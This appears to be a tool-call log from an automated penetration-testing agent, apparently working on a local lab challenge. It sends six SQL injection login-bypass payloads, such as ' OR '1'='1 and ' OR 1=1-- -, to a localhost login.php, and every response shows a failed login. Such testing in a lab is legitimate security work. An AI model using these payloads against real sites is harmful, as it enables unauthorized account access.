# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: tool-call-d1943a54f25c47a3ced34336
- **Identifier**: login_pwd_injection

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form:
    password: '{{params::row(p)}}'
    username: '{{params::row(u)}}'
fuzztag: true
https: auto
max-body-size: 1300
max-requests: 6
method: POST
query: {}
redirect-times: 3
runtime_id: df6994bf-168c-453a-99b7-4c179e533bea
timeout: 10
url: http://127.0.0.1:33003/login.php
variables:
    p:
        - ""
        - ''''
        - ''' OR ''1''=''1'
        - ''' OR 1=1-- -'
        - x' OR 1=1#
        - \' OR 1=1-- -
    u:
        - admin
        - x
        - x
        - x
        - x
        - x
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 1123,
      "duration_ms": 27,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 24\r\n\r\npassword=\u0026username=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 273,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 15 Dec 2026 15:41:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-211545_pid659411/temp/http-response-2628303976.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 15 Dec 2026 15:41:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/",
      "response_received": true,
      "response_size": 1322,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33003/login.php"
    },
    {
      "artifact_error": null,
      "body_size": 1123,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 23\r\n\r\npassword=%27\u0026username=x",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 272,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 15 Dec 2026 15:41:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-211545_pid659411/temp/http-response-1956840920.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 15 Dec 2026 15:41:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/",
      "response_received": true,
      "response_size": 1322,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33003/login.php"
    },
    {
      "artifact_error": null,
      "body_size": 1123,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 41\r\n\r\npassword=%27+OR+%271%27%3D%271\u0026username=x",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 290,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 15 Dec 2026 15:41:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-211545_pid659411/temp/http-response-3585651660.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 15 Dec 2026 15:41:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/",
      "response_received": true,
      "response_size": 1322,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33003/login.php"
    },
    {
      "artifact_error": null,
      "body_size": 1123,
      "duration_ms": 5,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 36\r\n\r\npassword=%27+OR+1%3D1--+-\u0026username=x",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 285,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 15 Dec 2026 15:41:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e

... [truncated 2543 tokens, 44401 bytes and 592 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/",
      "response_received": true,
      "response_size": 1322,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33003/login.php"
    },
    {
      "artifact_error": null,
      "body_size": 1123,
      "duration_ms": 3,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 39\r\n\r\npassword=%5C%27+OR+1%3D1--+-\u0026username=x",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 288,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 15 Dec 2026 15:41:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-211545_pid659411/temp/http-response-1841769647.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 15 Dec 2026 15:41:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/",
      "response_received": true,
      "response_size": 1322,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33003/login.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-211545_pid659411/temp/http-results-1221131073.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "200": 6
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=1 ===
[info] [1/6] http://127.0.0.1:33003/login.php -> status=200, body=1123 bytes, duration=27ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:33003/login.php -> status=200, body=1123 bytes, duration=11ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:33003/login.php -> status=200, body=1123 bytes, duration=6ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:33003/login.php -> status=200, body=1123 bytes, duration=5ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:33003/login.php -> status=200, body=1123 bytes, duration=4ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:33003/login.php -> status=200, body=1123 bytes, duration=3ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-211545_pid659411/temp/http-results-1221131073.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[200:6]

--- Request #1 ---
URL: http://127.0.0.1:33003/login.php
Path: /login.php
HTTPS: false
Status: 200
Size: 1123 bytes
Duration: 27ms
request #1 packet (preview):
POST /login.php HTTP/1.1
Host: 127.0.0.1:33003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 24

password=&username=admin
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-211545_pid659411/temp/http-response-2628303976.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 15:41:57 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1123

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Login</h1>
                <form action="login.php" method="post">
            <label for="username">Username:</label>
            <input type="text" id="username" name="username" required>
            
            <label for="password">Password:</label>
            <input type="password" id="password" name="password" required>
            
            <input type="submit" value="Login">
        </form>
        <p>Incorrect username/password</p>    </

--- Request #2 ---
URL: http://127.0.0.1:33003/login.php
Path: /login.php
HTTPS: false
Status: 200
Size: 1123 bytes
Duration: 11ms
request #2 packet (preview):
POST /login.php HTTP/1.1
Host: 127.0.0.1:33003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 23

password=%27&username=x
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-211545_pid659411/temp/http-response-1956840920.txt
Response (truncated):
HTTP/1.1 200 OK
